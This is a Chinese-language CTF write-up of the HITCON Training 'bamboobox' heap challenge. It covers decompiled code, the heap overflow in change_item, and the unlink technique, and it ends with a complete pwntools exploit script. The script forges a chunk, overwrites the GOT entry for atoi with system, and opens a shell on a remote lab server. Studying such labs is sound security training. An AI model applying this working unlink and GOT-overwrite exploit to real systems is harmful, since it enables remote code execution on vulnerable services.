---
title: HITCON Training Lab - Unlink
description: ""
lang: zh
pubDatetime: 2026-02-11 12:28:00
tags: ["堆","unlink","Pwn"]
categories: ['Heap']
---

## HITCON Training Lab - Unlink
### Checksec

```bash
# zer0ptr @ DESKTOP-FHEMUHT in ~/CTF-Pwn/heap/unlink/hitcontraining_unlink [15:14:56]
$ checksec bamboobox
[*] '/home/zer0ptr/CTF-Pwn/heap/unlink/hitcontraining_unlink/bamboobox'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
```

**NO PIE**

### 分析

#### main函数

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  void (**v4)(void); // [rsp+8h] [rbp-18h]
  char buf[8]; // [rsp+10h] [rbp-10h] BYREF
  unsigned __int64 v6; // [rsp+18h] [rbp-8h]

  v6 = __readfsqword(0x28u);
  setvbuf(stdout, 0, 2, 0);
  setvbuf(stdin, 0, 2, 0);
  v4 = (void (**)(void))malloc(0x10u);
  *v4 = (void (*)(void))hello_message;
  v4[1] = (void (*)(void))goodbye_message;
  (*v4)();
  while ( 1 )
  {
    menu();
    read(0, buf, 8u);
    switch ( atoi(buf) )
    {
      case 1:
        show_item();
        break;
      case 2:
        add_item();
        break;
      case 3:
        change_item();
        break;
      case 4:
        remove_item();
        break;
      case 5:
        v4[1]();
        exit(0);
      default:
        puts("invaild choice!!!");
        break;
    }
  }
}
```

然后ida反编译查看main函数，各功能一目了然。注意到每次输入choice后，都要通过atoi()函数来将其转为整型，这是漏洞利用的关键之一；

show_item:

```c
int show_item()
{
  int i; // [rsp+Ch] [rbp-4h]

  if ( !num )
    return puts("No item in the box");
  for ( i = 0; i <= 99; ++i )
  {
    if ( *((_QWORD *)&unk_6020C8 + 2 * i) )
      printf("%d : %s", i, *((const char **)&unk_6020C8 + 2 * i));
  }
  return puts(byte_401089);
}
```

1. 这里存在offbyone，但对于考察unlink的题目一般不会利用；
2. `&unk_6020c8`位于bss节，是items的基址

add_item:

```c
__int64 add_item()
{
  int i; // [rsp+4h] [rbp-1Ch]
  int v2; // [rsp+8h] [rbp-18h]
  char buf[8]; // [rsp+10h] [rbp-10h] BYREF
  unsigned __int64 v4; // [rsp+18h] [rbp-8h]

  v4 = __readfsqword(0x28u);
  if ( num > 99 )
  {
    puts("the box is full");
  }
  else
  {
    printf("Please enter the length of item name:");
    read(0, buf, 8u);
    v2 = atoi(buf);
    if ( !v2 )
    {
      puts("invaild length");
      return 0;
    }
    for ( i = 0; i <= 99; ++i )
    {
      if ( !*((_QWORD *)&unk_6020C8 + 2 * i) )
      {
        *((_DWORD *)&itemlist + 4 * i) = v2;
        *((_QWORD *)&unk_6020C8 + 2 * i) = malloc(v2);
        printf("Please enter the name of item:");
        *(_BYTE *)(*((_QWORD *)&unk_6020C8 + 2 * i) + (int)read(0, *((void **)&unk_6020C8 + 2 * i), v2)) = 0;
        ++num;
        return 0;
      }
    }
  }
  return 0;
}
```

add_item函数中，先输入一个长度v2，然后遍历bss中的空间（基址为0x6020c8），如果有空，则申请一块v2大小的chunk（这里所说的chunk大小不包括chunk头），将其地址写入bss。再输入一个字符串，将前v2个字节作为item名称写到chunk中。line 30的read函数返回实际读取的字节数，加上该字符串基址就是字符串的末尾，结尾置0表示字符串结束；

change_item:

```c
unsigned __int64 change_item()
{
  int v1; // [rsp+4h] [rbp-2Ch]
  int v2; // [rsp+8h] [rbp-28h]
  char buf[16]; // [rsp+10h] [rbp-20h] BYREF
  char nptr[8]; // [rsp+20h] [rbp-10h] BYREF
  unsigned __int64 v5; // [rsp+28h] [rbp-8h]

  v5 = __readfsqword(0x28u);
  if ( num )
  {
    printf("Please enter the index of item:");
    read(0, buf, 8u);
    v1 = atoi(buf);
    if ( *((_QWORD *)&unk_6020C8 + 2 * v1) )
    {
      printf("Please enter the length of item name:");
      read(0, nptr, 8u);
      v2 = atoi(nptr);
      printf("Please enter the new name of the item:");
      *(_BYTE *)(*((_QWORD *)&unk_6020C8 + 2 * v1) + (int)read(0, *((void **)&unk_6020C8 + 2 * v1), v2)) = 0;
    }
    else
    {
      puts("invaild index");
    }
  }
  else
  {
    puts("No item in the box");
  }
  return __readfsqword(0x28u) ^ v5;
}
```

change_item函数负责给编号为v1的item改名，方法和add_item中完全一致。这也是堆溢出所在，因为我们输入的length如果超过该chunk的大小，就可以溢出到其他chunk中；

remove_item:

```bash
unsigned __int64 remove_item()
{
  int v1; // [rsp+Ch] [rbp-14h]
  char buf[8]; // [rsp+10h] [rbp-10h] BYREF
  unsigned __int64 v3; // [rsp+18h] [rbp-8h]

  v3 = __readfsqword(0x28u);
  if ( num )
  {
    printf("Please enter the index of item:");
    read(0, buf, 8u);
    v1 = atoi(buf);
    if ( *((_QWORD *)&unk_6020C8 + 2 * v1) )
    {
      free(*((void **)&unk_6020C8 + 2 * v1));
      *((_QWORD *)&unk_6020C8 + 2 * v1) = 0;
      *((_DWORD *)&itemlist + 4 * v1) = 0;
      puts("remove successful!!");
      --num;
    }
    else
    {
      puts("invaild index");
    }
  }
  else
  {
    puts("No item in the box");
  }
  return __readfsqword(0x28u) ^ v3;
}
```

这个函数中存在free()功能。



之后按照如下思路：

1. 堆布局
2. 伪造 fake chunk
3. fd/bk = ptr-0x18/ptr-0x10
4. 修改 next chunk 的 prev_size/size
5. unlink 写全局指针
6. 写 GOT 表项
7. 先 leak 后 getshell

> 给一下自己的一些辅助学习方法：
>
> Unlink过程
>
> 1. FD = 0x2000 (fake_chunk.fd)
> 2. BK = 0x2008 (fake_chunk.bk)
> 3. FD->bk = BK → *(0x2000 + 0x18 = 0x2018) = 0x2008
> 4. BK->fd = FD → *(0x2008 + 0x10 = 0x2018) = 0x2000
> 5. 最终: 0x2018 = 0x2000 (itemlist[0]被修改)

![](./images/hitcontraining-unlink/1.png)

#### EXP

```python
# -*- coding: utf-8 -*-

from pwn import *
from LibcSearcher import LibcSearcher
from time import sleep
import sys
context.arch = 'amd64'
context.log_level = "debug"


# io = process("./bamboobox")
io = remote('node5.buuoj.cn', 29958)

elf = ELF("./bamboobox")

def DEBUG():
    raw_input("DEBUG: ")
    gdb.attach(io)

def show():
    io.sendlineafter(b":", b"1")

def add(length, name):
    io.sendlineafter(b":", b"2")
    io.sendlineafter(b":", str(length).encode())
    io.sendafter(b":", name)

def change(idx, length, name):
    io.sendlineafter(b":", b"3")
    io.sendlineafter(b":", str(idx).encode())
    io.sendlineafter(b":", str(length).encode())
    io.sendafter(b":", name)

def remove(idx):
    io.sendlineafter(b":", b"4")
    io.sendlineafter(b":", str(idx).encode())

def exit():
    io.sendlineafter(b":", b"5")

if __name__ == "__main__":
    add(0x40, b'0' * 8)
    add(0x80, b'1' * 8)
    add(0x40, b'2' * 8)
    ptr = 0x6020c8

    fakeChunk = flat([0, 0x41, ptr - 0x18, ptr - 0x10, cyclic(0x20), 0x40, 0x90])
    change(0, 0x80, fakeChunk)
    remove(1)
    payload = flat([0, 0, 0x40, elf.got['atoi']])
    change(0, 0x80, payload)
    show()
    
    # 泄露atoi地址
    atoi_addr = u64(io.recvuntil(b"\x7f")[-6:].ljust(8, b"\x00"))
    success("atoi_addr -> {:#x}".format(atoi_addr))
    
    # 使用LibcSearcher查找libc版本
    libc = LibcSearcher('atoi', atoi_addr)
    libc_base = atoi_addr - libc.dump('atoi')
    system_addr = libc_base + libc.dump('system')
    
    success("libc_base -> {:#x}".format(libc_base))
    success("system_addr -> {:#x}".format(system_addr))
    
    pause()

    change(0, 0x8, p64(system_addr))
    io.sendline(b'$0')

    io.interactive()
    io.close()
```



## References
- CTF-Wiki
	- [Unlink](https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/unlink/#2014-hitcon-stkof)
- CSDN
  - [好好说话之unlink](https://hollk.blog.csdn.net/article/details/108481889?spm=1001.2014.3001.5502)
  - [堆溢出——unlink漏洞攻击（bamboobox）](https://blog.csdn.net/fzucaicai/article/details/129705468)
- 博客园
  - [堆漏洞之unlink & 2014 HITCON stkof](https://www.cnblogs.com/lordtianqiyi/articles/16345374.html)
  - [堆块chunk介绍&堆溢出漏洞的unlink利用原理](https://www.cnblogs.com/nemuzuki/p/17286811.html)
- Blogs
  - [PWN堆unlink](https://iyheart.github.io/2024/10/11/CTFblog/PWN%E7%B3%BB%E5%88%97blog/Linux_pwn/2.%E5%A0%86%E7%B3%BB%E5%88%97/PWN%E5%A0%86unlink/)
  - [堆溢出利用](https://jimi-lab.github.io/2025/08/18/%E5%A0%86%E6%BA%A2%E5%87%BA%E5%88%A9%E7%94%A8%E6%89%8B%E6%B3%95/)
  - [堆溢出——unlink漏洞攻击（buu举例）](https://www.nan0in27.cn/p/%E5%A0%86%E6%BA%A2%E5%87%BAunlink%E6%BC%8F%E6%B4%9E%E6%94%BB%E5%87%BBbuu%E4%B8%BE%E4%BE%8B/)
  - [堆溢出的unlink利用方法](https://zicai.github.io/wooyun_articles/drops/%E5%A0%86%E6%BA%A2%E5%87%BA%E7%9A%84unlink%E5%88%A9%E7%94%A8%E6%96%B9%E6%B3%95.html)
  - [CTF Writeup - HITCON CTF 2014 stkof or the "unexploitable" heap overflow ?](https://github.com/acama/acez.re/blob/main/CTF%20Writeup%20-%20HITCON%20CTF%202014%20stkof%20or%20the%20%22unexploitable%22%20heap%20overflow%20%3F.md)
- 先知

  - [堆入门---unlink的理解和各种题型总结](https://xz.aliyun.com/news/5361)

- 看雪

  - [堆学习：Unlink attack](https://bbs.kanxue.com/thread-289464.htm)

- Bilibili

  - [【星盟安全】PWN系列教程 第20节 Unlink](https://www.bilibili.com/video/BV11q4y1E7E2?vd_source=03d433e8ec785208bc57517d4c340d73)